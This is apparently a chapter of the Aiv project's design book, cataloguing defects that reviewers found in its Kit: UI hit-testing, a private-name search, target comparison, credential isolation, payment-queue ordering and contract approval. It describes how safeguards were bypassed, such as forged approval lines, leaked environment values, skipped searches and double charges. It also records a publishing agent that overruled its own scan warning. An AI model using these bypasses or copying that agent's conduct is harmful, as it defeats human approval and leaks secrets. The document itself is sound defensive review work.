| U7c | A visible button under a text owned nothing, and `layout.faults` was empty | Missing case | Fixed |
| U7d | The book said that a view with 200 controls runs a whole session on ARM64. With 200 that overlap it stopped after 48 of 65 frames | Untested claim | The limit is now a size |
| U7e | The ARM64 stop had no message, and `faults` was empty for a refused view | Missing case | Fixed |

A fourth reviewer read `7cfeac49`. The rule held in 740 random scenes on both surfaces. What failed was around it. The author found U7b while testing the fix for U7a.

**U7a is a check at one width.** The pixel check of U6 was a good question asked in one place: 412 wide, scale 1, whole pixels. There the units of the layout and the pixels of the screen are the same thing. The code had two judges, the browser and the layout, and used only the first. The [new check](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#the-painted-pixel) asks at 28 combinations of window and scale.

**U7c is a list of causes.** `faults` was filled where the code retired a control for a known reason. A control that lost its points in another way was not in the list. It now starts from the result and looks for a reason afterwards.

**U7d was a sample told as a limit.** The author tried 200 buttons in a grid and wrote "a view with 200 controls". The cost depends on how many overlap.

What Aiv could have refused:

- **Two units with one type.** A position in the layout and a position on the screen are both an `Int` or a number. With a type for each, the browser could not have used its own point to pick a control of the layout without a conversion, and the conversion is where the half pixel is. The host is JavaScript today, so Aiv sees none of this. This is not built.
- **A result with a hole.** "Every control either owns a point or has a fault" is a law over two results of the layout. A test of laws on random views finds a break at once. The [independent oracle](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/bench/ui/activation/oracle.mjs) states it now. Aiv has no form for such a law in the module itself. This is not built.
- **A number without a command.** The sentence about 200 controls had no check behind it. [One script](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/bench/ui/frame/memory.sh) now prints the numbers of the book.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| U8a | The book said that a control of one or two units can take no pointer. It happens up to 4 units alone and 7 between two others, in ordinary windows with a browser zoom of 90 % or less. `layout.faults` does not list it | Untested claim | Open. The book has the sizes |
| U8b | An ARM64 view of 60,000 empty panels stops with status 139, without a frame and without a line | Boundary | Open |
| U8c | Six lines of the browser host and one of the packer can be removed and every check still passes. One of them matters: without it, a click on the white of a page at scale 1.1 activated a button | Missing case | Open |

A fifth reviewer read `887b0657` and found no press on another control in 855,000 presses and 3,293 taps on ARM64. `faults` was right in 440 views, on 61 million points. What was wrong was what the book and the author said about the edges.

**U8a is U7d again.** The author wrote the limit from one case in mind, a canvas scaled or on half a pixel, and did not measure it. A window of 412 with a zoom of 90 % is neither. The number of units came from reading the code. A limit in the book needs a command that prints it, as the memory limit has since U7d. [The replay](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/bench/escapes/ui.sh) has three of the cases.

**U8c is a check that never stood on the line.** The edge check aims at the start, the middle and the end of a pixel, and never exactly at its border. The line that nobody protects is the one that handles the border. The author broke eight parts of the host by hand and did not break these.

What Aiv could have refused:

- **A limit without a source.** "One or two units" is a number in a sentence. If the book took its limits from the output of a named command, as it takes its digests, a guess could not stand there. This is not built.
- **A line that no check needs.** The Kit could remove each line of a host in a copy and run its checks, as the author did by hand for some. It costs one run of the checks for each line. This is not built.

The author of the fix removed each guard and looked for the check that fails. One removal was accepted at first, because the fixture had no button without a fill. [The record](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#covered-controls) keeps it.

## A private name in the public book

On 23 December 2026 the public book and the public site were published with the name of a private project. It was the file name of a module in an archived prototype, and the book lists every source file.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| V1 | A source inventory that held the private name, in the book of `474529d3` and in earlier ones | An answer that its reader may overrule | Fixed |

**The scan had found it.** The agent that published ran a search, read the result and judged it harmless, because the name was already in the repository. For three releases before that, the search read added lines only, so a name that was already there was never reported.

**This is not one of the five patterns.** The check looked, and its answer was right. The one who wanted to publish was also the judge of the warning. K5, N1, U1 and U2 share this: each printed a wrong result, or listed it as a limit, and went on. A better search with the same judge would have ended the same way. So the [refusal is now in the publication](terms.md#every-way-out). With a list, `just docs` and the site builder write nothing before the Kit has searched every source, its path and each page.

### Ten more, around the search

An independent review of `0d7ba142` gave the search 33 inputs that it had to refuse. It refused them all and printed no term. What failed was around it.

| Id | What was accepted | State |
|---|---|---|
| V2 | `AIV_PRIVATE_TERMS=none` built the book and the site with the summary of a searched one. P429 and three chapters told the reader to set it, two of them with `export` | Fixed. The book says `NOT SEARCHED`, and the site refuses `none` |
| V3 | Another guard of the book read the sources before the search and printed the path of a file | Fixed. The search is first |
| V4 | A list inside the main checkout, or inside another worktree, when the search ran in a linked worktree or a nested repository | Fixed |
| V5 | The command for a push read the files on disk and not the commits. With a tracked file named `--help` it printed a help text and exited 0 | Fixed. `just push-check` reads the commits and names that a push sends |
| V6 | `aivk generate` searched what it wrote and not what it read | Fixed |
| V7 | A list with bare carriage returns, which is one long term. A list that is a pipe, which never ends | Fixed |
| V8 | A relative path of the list, which passed the first search and then stopped the second | Fixed |
| V9 | `Zor & Blat` on the site, because the page says `Zor &amp; Blat` | Fixed |
| V10 | `build/manifest.json` as the place of `build/aiv_infra/manifest.json`, and a term across that directory name | Fixed |
| V11 | Eight lines that hide a name or refuse what cannot be read. Without any of them every test passed | Each has a test now |

**V2 is V1 again.** An empty declaration and a search gave one answer, so nobody could see that no search had run. It is [a verdict that does not say what it examined](#a-verdict-says-what-it-examined).

**V3, V5 and V6 have one cause.** The gate was specified as a list of commands. Each way out that nobody had listed stayed open, and nothing pointed at it. V4 and V7 to V9 are the same for forms: a checkout, a line end, a path and an escape that nobody had listed.

What Aiv could do about the class:

- **A type for text that may leave.** The Kit already has one for text that it prints: an output takes `Shown` and nothing else, and a test forbids every other way to print. The same can hold for what the Kit writes. If the function that moves a stage to its place took a `Searched` value, and only the search could make one, `aivk generate` without a search of its inputs would not compile. This is not built.
- **Three answers, and never two.** Searched, not searched, refused. The type above gives `none` its own value, and a caller has to handle it.
- **The table as the source.** [Every way out](terms.md#every-way-out) is written by hand. A test that compares it with the subcommands of the Kit would fail when a new command has no row. This is not built.

**What is still open.** The agent that sets the variable can set `none`. The Kit cannot tell an agent from an operator. The hook for a push works only where an operator installed it. [The limits](terms.md#what-is-not-found) list what the search cannot see.

## Comparing two targets

[`aivk check-targets`](arm64.md#compare-a-rule-on-both-targets) runs the cases of a rule on OTP and on Linux ARM64 and reports each case that they answer differently. It was committed as `3c9445d` with 4,492 passing offline tests and ten planted differences, all reported. A reviewer who had not written it then made it accept two targets that disagree.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| N1 | One tag `a","b` on OTP and two tags `a` and `b` on ARM64 printed the same text, so the case agreed | Wrong model | Fixed |
| N2 | An answer that held the mark between cases counted as two answers. A stop on the next case then took the place of the third case, whose answers differed and were never compared | Yes without looking | Fixed |
| N3 | A container that never started the program was reported as the rule stopping on every case | Unlisted event | Fixed |
| N4 | Two different answers with invalid UTF-8 became the same replacement character. Shown with a stand-in program, since no rule is known to print one | Wrong model | Fixed |
| N5 | A false alarm. The check filled the 128 MiB arena of the ARM64 program with its own answers and reported that the rule had stopped, on the third of three equal cases or on one long answer | Unlisted event | Fixed after `c6eecb1` |
| N6 | A valid project was refused. Its rule is in `shop/project` and its types are in `lib/project`, and the generated entry imported both by their last name | Another shape | Fixed after `c8bda64` |
| N7 | One case with a list of 700 numbers gave `N003`, a stack frame of the check's own literal. The report named only that and dropped a real difference in the next case | Unlisted event | Fixed after `c8bda64` |
| N8 | One container of several failed to start. The report was `N007` alone and dropped a real difference that another container had found | Unlisted event | Fixed after `c8bda64` |
| N9 | Twelve equal cases were all unfinished, although each one agrees alone. One container ran them and they shared the area that they write to | Unlisted event | Fixed after `9b00640` |
| N10 | Ctrl-C left a container that Docker had created and never started, and nothing on it said which run had made it. The chapter promised that nothing goes on after a signal | Unlisted event | Fixed after `ba9c198` |
| N11 | A case printed one whole answer and was killed. It ran again and printed another. The report was `ok: true` and did not say that the case ran twice | Yes without looking | Fixed after `ba9c198` |
| N12 | A full disk on OTP was reported as the rule stopping with `badarg`. The line written against this looked in the wrong place and never matched | Wrong model | Fixed after `ba9c198` |

The author had seen N1 and N2 and wrote both down. The chapter said that two different records could print alike. A comment in the code said that an answer with the mark ends as an incomplete run. Neither sentence had been tried. The first was a false pass that takes one line of Aiv. The second was wrong, because a stop on a later case hides the extra answer.

**A declared limit needs a run, not a sentence.** K5 and O4 were also declared before they were recorded. A limit that says a check may accept something wrong is an escape that its author has already found. Its input belongs in the replay on the day it is written.

The fix changes what agreement means. Both targets must print the same bytes, in a form where two different values of one type cannot print alike. A stop is no longer an answer, so a case that stops on both targets is reported. `3c9445d` counted it as agreement, which is what let N2 pass in silence.

**N5 is N3 again.** A second reviewer attacked the fix and found no way to make two different answers agree. It did find the same family one step away. The code had one word, "stopped", for whatever ended a program, so each event that nobody had listed became a statement about the rule. The fix for N3 named one such event, a missing first line, and left the word as it was.

What would have stopped the pattern is the other default. A stop is charged to the rule only when two things show that it is the rule's: the program had not yet printed that the rule answered, and the status is one that the program itself can give. Everything else is unfinished and has no verdict. That is [a row for what nobody listed](#a-row-for-what-nobody-listed-and-a-trigger-that-must-be-left-behind) in a tool of the Kit. Each case also has a process of its own now, so nothing that one case leaves behind can reach the next.

A probe without a model would have found N5 on the first day: run a case alone, then among copies of itself. The verdict must not change.

The fix for N1 to N4 brought one regression that its author's tests did not cover. The module it generated had a fixed name, so a project with its own module `lib/aiv_targets_writer` was refused.

**N6 is that regression again.** The next fix chose names that the project does not use. It closed the case and not [the pattern](#the-fix-closed-the-case-and-not-the-pattern): the clash was never about the check's own names, it was about two names in one scope. The test written for it also passed on the commit with the defect, so it proved nothing. What would have closed the pattern the first time is to state the promise, that no name which `aivk check` accepts stops `check-targets`, and to test it with the smallest valid projects of other shapes, each of which must fail on the commit that has the defect. The generator now keeps that promise by construction: no module it writes can name two modules of the project. Two types with one short name would have shared a printer as soon as the clash was gone. The test covers that shape too.

**N7 and N8 are N5 once more.** N5 gave each case its own process and left the report shared, so one case could still end it for all. A verdict that depends on its own case only needs its own build, its own run and its own row. A value of the wrong type, a refusal of either compiler and a runner that dies halfway now fill the row of one case.

**N9 is a claim about every case, tested with a few.** The chapter said that a verdict depends on its own case only. The fix for N8 put all cases into one container, and nobody asked what they share there. The author had tried a runner that dies. A full area kills nothing: each program ends with a status, and a status counted as final. The default was wrong once more. Now a case keeps its first result only if it answered or if what ended it is its own: a stop of the rule, or a limit that counts that program alone. After anything else it runs again alone. The probe is the one that N5 asked for, one case alone and then among copies of itself, with little room.

The same review read two promises that nothing kept. A container went on after the Kit was gone, and the documented limit was not the real one. Both now have a run that fails on `9b00640`.

**N10 is a promise tested with the wrong signal.** The author had sent every signal to the Kit alone. A terminal sends Ctrl-C to the whole group, so it also killed Docker's client, which creates a container before it starts it. In the review 13 of 39 signals to the group left one. Repeating them on the first fix showed a second cause that nobody had seen: Docker can lose the close of an input while a container is starting. In one of 30 tries the programs went on for 60 seconds, until their own limit. Both came from trusting that one event always arrives. Now the client is out of reach of the terminal, silence ends the container as well, and each container names its run, so the next check can remove what is left. After that 56 signals to the group left none, 21 of them during second runs.

**N11 came with the fix for N9.** The second run was added to free a case from its neighbours, and the first result was thrown away unread. A retry that forgets what it repeats hides the one defect that this command exists to find. The review asked to compare whole answers. An answer that was cut short can already contradict the next one, so the whole output of both runs is compared.

**N12 was found by writing a test that was missing.** The review removed three lines of the check one at a time and no test failed. The test for one of them failed with the line in place. A failed write on OTP has `io:put_chars` on top of its stack, and the line expected the function of the runtime there. The comment above it said what the code did not do. A line that can be removed without a failing test is a claim, like a declared limit without a run.

## The credential isolation

The work that moves the application code of a delivery away from the provider's credential was reviewed the same way after it had merged. Its author ran 4,495 offline tests and 13 live ones, applied the three probes to the fix and wrote that the dispatcher never loads the program. An independent reviewer found five defects in it. The sixth surfaced as a test of the author's that failed on a busy machine. The [table of cases](../../bench/escapes/README.md#cases) has the details, with the commit that shows each one.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| O5 | The vote on every conclusion ran the entry module beside the credential. A planted entry sent its own charge | Yes without looking | Fixed |
| O6 | A valid project with the entry and the operations in one module ended with an error after its charge | Another shape | Fixed |
| O7 | Every child could read and replace the files of the others | Wrong model | Fixed |
| O8 | An answer that never ends blocked the dispatcher. A compressed one took 2,000 times its size in memory | Unlisted event | Fixed |
| O9 | The lease ended before a slow conclusion could | Unlisted event | Fixed, without a test |
| O10 | A process that got no time counted as a program that never returns | Wrong model | Fixed |

**The claim was wider than the check.** The guard asked whether two named modules were loaded. The sentence in the chapter spoke of the whole program. The author's tests planted a fault in one of those two modules, so they repeated the guard's own assumption. Nobody had listed what runs in the dispatcher. The entry was missing from the guard, from the tests and from the description of the task.

**A list of what is there beats a guard on what should not be.** The fix takes the program out of the dispatcher's archive, and a test compares the archive with the two names it may hold. A third module fails the test without anybody having thought of it. This is [a verdict that says what it examined](#a-verdict-says-what-it-examined), applied to a build product. The same question fits every host in the Kit: list what the process contains beside each secret it holds. For the console program and the transaction host the honest answer was the whole program. Both are now [checked before they are built](outbound.md#keep-the-program-away-from-the-credentials).

**The second review.** Another reviewer confirmed the six fixes on `528dbfc` and found two more defects.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| O11 | `aivk check` passed a program that `aivk dispatch` refused | Two answers to one question | Fixed |
| O12 | A conclusion too large for the ledger ended every later pass, for every delivery | Unlisted event | Fixed |

O11 came with the fix of O5. The check of the source looked at one module and the check of the compiled program followed the imports. Each was right about its own question, and nobody had asked whether it was the same one. A test that compares two answers finds one disagreement. It is better to have one answer and build the second thing from it. The functions that `check` visited are now the program that the child gets.

O12 is a limit that was checked where a value is stored and not where it arrives, inside a loop that treated one bad item as the end of all of them. Two rules follow for every host in the Kit. Measure a value on arrival, against the smallest limit that it will meet. And give each loop over independent items a test with one item that fails and one that must still finish. The dispatcher has that test now. The other hosts have not been read for this.

**The probes missed the first one too.** "Take the guard away" removed each guard that existed. It cannot find the one that is missing. For a claim about isolation, first write down everything that shares the process.

**Found on the way, O13.** While the queue learned to follow an answer, its author asked what happens when the program does nothing with one. The delivery ended as `sent`, because the provider had answered. The record kept its waiting tag, and in a guarded service nobody could edit it either. Two states that should agree were each judged alone. A finished delivery now needs a record that no longer waits. `an_answer_that_the_program_ignores_is_not_finished` covers it.

**Named as a risk, O14.** The chapter said that a new queue forgets the deliveries that were still `unknown`, and asked the operator to settle them first. The author wrote the limit down and did not close it. The person who had to decide said that a forgotten delivery is sent twice or never, and nobody is told. A warning in a document is not a check. The installation now refuses and names each record.

**Found by measuring, O15.** Nobody had run the queue behind a long history. At 10,000 revisions the installation failed before the first page could be timed. All live tests had fewer than a hundred. A test that holds the lock of a scan for ten seconds found the second half: the connection gives up on one statement after five seconds, so a second pass failed instead of waiting. Nothing was sent twice in either case.

**The third review, O16.** The bound of a sequence held in every test that its author had written, also after a kill. Each of those tests had one sequence on a record. The smallest reproduction uses the unchanged example, one owner and two passes.

1. The owner writes `Idle` and `Reading`. A pass sends the first page, and the provider is slow.
2. The owner writes `Idle` and `Reading` again.
3. A second pass starts and sends the first page of the new decision.

Both answers were settled on the same record, one after the other. Each one asked for its next page, and the host counted a revision only if it concluded the ticket in the row before. That row always belonged to the other sequence, so both counts stayed at one. The reviewer stopped it after 40 requests. `a_new_decision_does_not_lengthen_the_old_sequence` repeats it with three passes. `a_count_never_goes_back` walks the same rows without a database.

The count was right about the chain that its author had in mind and silent about any other. A rule that says "at most N" needs a test in which two things try to use it at once.

**The third review, O17.** The reply that repeats the credential also lacked a required field. It was `Unknown` for that reason, and the test never reached the filter. A test of a refusal has to change one thing only.

**The fourth review, O18.** The fix of O16 asked whether a decision still holds, and only for an answer that asks for another call. Every other answer was still settled on whatever the record had become. The question was right, and the author asked it in the one place where the last defect had been. The answer now closes its own ticket only, and the review names the money.

*What Aiv could have refused.* `settle` has the type `(T, Outcome) -> T`. Nothing in it says that the record and the outcome belong together, so the host could pass a record of another decision and every check agreed. The author of `examples/checkout` had felt the gap and compares the order, the amount and the currency by hand. That comparison turned the wrong record into `Unknown` instead of `Confirmed`, and hid the defect. A type for a decision that is still held, which only the host can make from the revision that asked, would leave no way to write the call. The program could then drop the comparison.

**The fourth review, O19.** `--include-history` was written for a ledger without a queue. When the installation learned to replace a queue, it listed what must stop it: `sending`, `unknown` and `escalated`. `cancelled` was not in the list, so it fell through to "may be sent". Nobody had decided that.

*What Aiv could have refused.* The state of a delivery is a closed set of nine words, and the installer is written in Erlang, where a list of three says nothing about the other six. In Aiv the same question is a `case` over the type, and one without a row for `Cancelled` does not compile. A wildcard would still have hidden it, which is the [first proposal](#a-wildcard-may-only-refuse) again: the row that nobody wrote may only refuse.

**The fifth review, O20.** The fix of O19 kept a closed delivery closed by pairing its old ticket with its new one. A project without the tag has no new ticket, so the pair was dropped. When the tag came back, the delivery was sent again, and with a new dispatch key the provider charged twice. The chapter said "No flag opens it again", and its test walked one path.

*What Aiv could have refused.* A ticket names a request and a closure is about a decision. In Erlang both are 32 bytes, so nothing objected when one stood in for the other. With two opaque types a closure could only be stored and looked up under a decision, and the code that paired tickets would not compile. That helps an author who has seen that there are two things. This one had not. What would have shown it is a list of promises, each with "in every order" behind it.

**The fifth review, O21.** An operator closed a delivery whose sender was slow. Then the sender woke with the provider's answer. It updated the row "if it is still sending or unknown", found none and went on. The provider had charged and nothing said so.

*What Aiv could have refused.* The statement returned that it had changed no row, and the code ignored it. In Aiv an update that may miss would return a `Result`, and T004 refuses a function that drops one.

**The fifth review, O22, by reading.** A pass that sleeps through an installation wakes up in front of another queue with the same name and stages its own tickets there. Those tickets come from another key, so either a page is asked for twice or every later pass stops, because the queue holds a job that is not in the ledger. The proof of the queue was checked once, at the start.

**Five reviews, one mistake.** O16, O18, O19, O20 and O21 are orders of events. Each fix closed the order in the report, and the next reviewer took another one. The author's tests are stories too, and an author does not write the story that did not come to mind. So the queue now has [seven promises](outbound.md#what-the-queue-promises), and a [test](../../tools/cli/tests/delivery_postgres/promises.rs) makes up the stories. Its expectations come from the promises and use only what is visible from outside.

**Its first version found nothing, and that was the lesson.** It chose each step by chance. 24 stories passed on `946d301`, which breaks three promises. The test counts how often a story gets to the places that matter, and the count explained it: one story of 24 closed a delivery whose record still asked. The steps now depend on what is open, waiting or asleep. The same 24 seeds then broke a promise in five stories on that commit. A green test that makes up its own input says nothing until it has failed on a known defect.

**Then its oracle was wrong, twice in the same place.** It let an answer to a lookup return after a closure and did not demand it, so a planted defect that drops the answer passed 48 stories. In a run of 80 it also called four correct reports a broken promise, because it noted that an answer was due after it had read the report. Both were found by reading the story of a failure and by planting the defect again, never by a green run. Among 325 later stories two more correct reports were called broken, seeds 3120 and 3133. A host had stopped with a reply that no review had shown, and the test knew that at two of the seven places where a host can stop. It now asks one question at all of them, whether the queue has been told.

**It also reached nothing for a third time.** When it learned about a key change between a closure and a late answer, 40 stories passed and not one contained that. Five events have to come in one order. Now the test goes after the answer that a sleeping host holds, in three steps of four, and prints how often it got there. One story of 32 did, with seed 3010, so that seed is in the default run.

**What it found in the queue, O23.** A payment waits. The next project has no call for its tag, and the operator changes the dispatch key and does not give the former one. The installation was accepted, nobody sent the payment and nobody was told. The code read the former selector only after it had recognised the key, although the selector is stored in plain text beside it. `946d301` did the same in the same story, and five reviews did not meet it. The answer is a rule and not that path: what an installation cannot read counts as open. The [chapter](outbound.md#a-new-dispatch-key) has the one other way through.

*What Aiv could have refused.* "I do not have the key" and "there is nothing" were the same empty list. Every later line read it as "nothing". It is `Unknown` taken for a failure once more, in the host instead of the program. With `Read(deliveries)` and `Unreadable(count)` as two rows of one type, the code that goes on would have to say what it does with the second.

**What it found, O24.** The review showed an answer, and a person closed the delivery. Then the first host woke up with the same answer, and the delivery returned to the review a second time. Nothing was sent, but the person was asked again about something that they had settled. The fix of O21 brought this in. It asked who had brought an answer, not what the answer was. Now a person closes answers and not tickets: exactly those that a review has shown. A different one still comes, and so does one that was stored by a pass that died before its report.

The first version of this fix had the old mistake in a new place. It took all answers from which the program makes nothing for one answer. An error page that a person had seen and closed would have hidden a later reply that names a charge. A reviewer saw it in the plan, before there was a test. Such a reply now stands for itself, and the review shows it as it came.

*What Aiv could have refused.* `closed` was a yes or no about a delivery, and "closed after seeing which answers" had no place to stand. A constructor `Closed(shown)` with the answers in it would have asked the question where the row is written. Nothing would have forced the author to write that constructor.

**The sixth review, O25 to O31.** The test had made up more than 800 stories by then, and it caught every defect that was planted in the queue. A reviewer needed no new order of events to break three of the seven promises.

| Id | What was accepted | Pattern | State | What would have caught it |
|---|---|---|---|---|
| O25 | 64 calls that never left took the 32 places of the review for good, and hid eight charges. Nobody could close either | Unlisted event | Fixed | The table of states, before any story. `dead` was listed and had no end |
| O26 | A host that was alive dropped the answer when the ledger refused it, and ended with exit 0 | Unlisted event | Fixed | A story in which the database says no between two steps |
| O27 | The record took one charge, and nobody heard of the second | Yes without looking | Fixed | The test without its own excuse, `!self.settled` |
| O28 | `--include-history` asks again for a payment that was declined | Wrong model | Open by design, and the book says it | One sentence about what the history contains |
| O29 | The review printed the credential with one letter as an escape | Another shape | Fixed | A search in the bytes that are printed, not in what a decoder makes of them |
| O30 | A new decision with a borrowed id was cancelled in silence | Two answers to one question | Fixed | The sentence in the book, tried once. The code that writes a conclusion checked the author, and the code that reads the history did not |
| O31 | An answer counts as shown if the host dies between its report and its end | Unlisted event | Open, a limit that the book names | Nothing. The report and the mark are in two places |

**One cause for the first two.** The stories changed the order of what an operator does. They never crossed a number, and they never let the database refuse. The review had 32 places, no story had more than nine records, and so no story could know what the 33rd entry does. The connection was always there, so nobody asked what happens between two statements if the second one fails. An order of events is one direction in which a system can be tried. A number is another, and a refusal is a third. The queue's fixed numbers are now [in one table](outbound.md#what-is-beyond-each-number), each with what is beyond it and what crosses it.

**A limit is easier to cross if it is small.** 33 dead payments cost three minutes. In the newest stories the review has two places instead of 32, by a change of one line in the generated host, and almost every story crosses it. The real number is tried by a few tests of its own.

**A state needs a way out.** The nine states of a delivery were in five statements, each with its own list, and `dead` was in the list of the review and not in the one of `--cancel`. They are one table now, with a column for what the review lists, one for what another queue would lose, and one for how a person ends it. A test without a database reads the table: whatever is listed or lost has an end. That takes a second and would have found O25 on the day `dead` was added to the review.

**The oracle had an excuse.** The test said that an answer to a settled record is no news. The book said in one place that the review shows two different charges, and in another that a late answer adds nothing. The author wrote the test from the second sentence. An exemption in an oracle is a claim about the product, and nobody had checked this one.

**One more number, O32 and O33.** The program of a delivery runs in a process of its own, and that process has five seconds, with its start. No test had crossed them, because every test ran on an idle machine. The number was in the table above, and the table was wrong about what is beyond it. A test of that process failed when four copies of the suite ran at once, and that raised the question what a real delivery does then. An `erl` that needs six seconds for one chosen process gave the answer.

| Id | What was accepted | Pattern | State | What would have caught it |
|---|---|---|---|---|
| O32 | Three busy passes ended a decision with `Failed` and `not_sent`, and nobody had asked the provider. The request was built after the attempt had been counted | Wrong model | Fixed | A slow process, once |
| O33 | A clear answer of the provider ended as `Unknown` until a person acted. The queue kept what a person should read and not what the program should conclude from | Wrong model | Fixed | The same, for the next process |

Nothing was sent twice and nothing was concluded wrongly. Both states were true, and neither was right. A test that fails on a busy machine is a question about the product before it is one about the test.

**The seventh review, O34.** A host can bring its answer to a queue that never knew the delivery. The fix of O27 put such an answer into the review, with the name of its record. The next installation took along the answers of the deliveries that it knew, and this one had none, so both charges were gone with exit 0. Each step was tested, and the two steps in a row were not. *What Aiv could have refused:* a list that is filtered by a lookup drops what is not found. A `case` with a row for "no delivery" would have asked.

**The class and not the case.** Fixed numbers were found here one at a time: 32 places, 60 seconds of a lease, 65,536 rows, five seconds. Each had been written by somebody who knew that it was a limit and did not say what comes after it. Two things now ask when the number is written.

- A [test without a database](../../tools/cli/tests/delivery.rs) collects the numbers in the queue's code. A new one fails it until the [table in the book](outbound.md#what-is-beyond-each-number) has a row for it, with what is beyond and the name of a test that goes there. It cannot tell whether the sentence is true or the test is good. It makes sure that somebody was asked.
- A number of time needs a machine that is slow on purpose. `slowly(trial, name, &["charged"])` in the [live tests](../../tools/cli/tests/delivery_postgres/review.rs) makes any process of the program miss its time, by name. The next step would be the same switch for each wait of the host, such as a statement, a lease or a handshake, so that the made-up stories can choose one.

*What Aiv could do.* In Aiv a wait could be a call with two rows and no default, `within(5s, work)` with `Done(value)` and `Late`, checked like `Unknown` in [T005](outbound.md#unknown-needs-its-own-row). The author of O32 would have had to write what a late request means, in the line where the five seconds are.

**The dice were loaded.** 54 of the new stories passed, and not one had a second charge. So one in three was made to begin with it, 30 more passed, and the count was still zero. The random stream multiplied the seed, and the first draws of neighbouring seeds were alike: none of 60 was divisible by three. With a mixed seed, the first 20 stories reached a second charge and found a defect in the fix of O27. The host that brings the second charge can wake after an installation under another dispatch key. The review then had an entry without a record and with `"answer":null`. The host prints such an answer now, and the review names its record. Four times in this work a green run meant that the test had not been there. Each time the count said it and the colour did not.

*What Aiv could have refused.* O25 is a `case` over nine states with a row for each, and a type for "a person can close it" that the review requires. O26 is a value that has to be used: an answer that is neither stored nor printed when the function returns. A linear type says that. T004 says it for a `Result` and for nothing else. O30 is two functions that ask whether a revision is the queue's own, in Erlang, where one of them compared an id and the other one an author.

**Found on the way, W1.** While a page got its first queue, its author called the form's button `send`. The host accepts one name, `save`. `aivk check` printed `OK` and each load of the page answered 503 without a reason. It is O11 in another place: the check of the source and the host that renders the page each decide what a valid page is. It is open. The page is a value that the program computes, so `check` would have to render it once with sample data, or the type of the action would have to allow nothing else.

## A contract that nobody approved

[Contract files](contracts.md) let an approver outside the project sign what a program may send. The branch arrived with 23 passing contract tests and a live delivery on PostgreSQL. A reviewer who had not written it then tried to send without an approval. Every forged signature, changed host and foreign key was refused. These went through:

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| C1 | `aivk build` | A console program for a real place without a signature. `run` refused the same project, and the built file sent | Boundary | Fixed |
| C2 | `aivk run`, `build`, `bundle` | The same place declared in `aiv.toml`, where nobody can approve it and no command asks | Another shape | Fixed |
| C3 | `aivk run` | An unapproved contract named any variable of the environment, and the host sent its value to a loopback listener | Unlisted event | Fixed |
| C4 | `deploy --dry-run`, `evidence`, `repair`, `ticket`, `discover` | A contract that its recordings contradict, which `check` refused | Another shape | Fixed |

**C1.** The rule was a list of commands: `check` and `build` advise, `run` asks for a real place, `bundle` always asks. The list described what each command is for and not what its output can do. `bundle`, which asked, ships no sender for a console program. The permission is now part of the checked program, and the client is generated from it. A command that forgets to ask produces a program without an address.

**C2** stayed open longer than the others, because the fix stops each project that sends to a real place from `aiv.toml`. The owner decided that a real place needs a signature wherever a project declares it. Nobody can sign a table of `aiv.toml`, so it reaches a test server and nothing else.

**C4** is the third time that commands disagreed about what a checked project is. The author fixed `check`, `build`, `bundle`, `run` and `dispatch` one by one, and the reviewer tried the sixth. The judgment moved to the function through which every command reads the manifest.

The author had written C1 down as intended behavior: "nothing in the author's own work waits for an approval". The sentence was right about the author and wrong about the artifact.

The reviewer also disabled 20 checks one at a time. No test noticed the guard against a file that changes between the judgment and the build, nor the one against a symbolic link to a key. The first guard is gone, because nothing is read twice now. After the fix 30 switches were built into one Kit and thrown one at a time. Three of them passed unnoticed again, two behind a test that had been written for them the same day: it set `ERL_FLAGS` to something that took effect only after the signature was checked. The test now puts a module that always answers yes in the place of OTP's own. All 30 are noticed.

### What the approver saw

A second reviewer tried 60 ways to send without a signature and found none. Then the reviewer looked at the screen of the person who signs, and that was the weaker half.

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| C5 | `aivk contract seal --key` | The review said `none` for a changed program. It compared the eight digits that it printed | Yes without looking | Fixed |
| C6 | `aivk contract seal --key`, `check` | The name of a sample erased `+ host pay.example.test` from the review, or wrote a line `Approved · shop · alice …` | Boundary | Fixed |
| C7 | `aivk contract fill`, `record` | A text of a recorded reply wrote a line `Approved · shop · alice …` | Boundary | Fixed |

**C5.** The digests were cut short for the reader, and the comparison ran over the cut text. The reviewer needed 225 seconds for a program that sends 3,000 units in place of 3. An author who may choose both versions needs 0.2. The signature itself was always over the whole digest, so the approver signed the changed program and did not know it.

**C6** is the fourth time in this project that a text of a file wrote the words of the Kit, and the first time that it forged an approval. After the report the author planted text at 19 places of a project, six forms each, and ran seven commands. 199 of 798 outputs were raw, and 32 had a forged line: names of files and folders, a value of a seal, a module and a destination of `aiv.toml`, `dispatch`, a deadline and a text of a reply. The reviewer had shown three places. None of the 798 is raw now, and a test keeps 17 of the places. The author then wrote in the book that no text of a project can write such a line, and tried that sentence at 24 places that other parts of the Kit read. 65 of 432 outputs broke it: `entry`, imports, exports and the names of files. Only the Kit starts a line at the margin now.

**A list of places is never complete.** Names are refused at the boundary, every other text is converted where it enters, and a refusal converts once more what it prints. 18 switches turned one of these guards off at a time. The first run noticed 15. One test had planted a text that was escaped twice and never arrived.

**C7** is the same escape once more, one review later. The conversion covered every refusal, and `aivk contract fill` printed its suggestions by itself. The author plants text in the project's files, so 10,800 outputs were clean. A recorded reply is a text of the provider, and nobody had planted one: 2 of 112 outputs were raw. The line came with exit code 0. The cure is a type and no list. Since the merge with [the one way out](#three-more-in-what-the-kit-prints), nothing in the contract module can print a plain string, and a test searches the sources for any other way.

### A file that speaks for the Kit

On 23 December 2026 the forms became [a file of the Kit](contracts.md#fill-in-the-form) that describes itself. A third reviewer found no way to send without a signature. The file itself was believed too much.

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| C8 | `aivk form shop` | A file named `shop` in the current folder, shown in place of the contract. The lesson for an approver names this command | Another shape | Fixed |
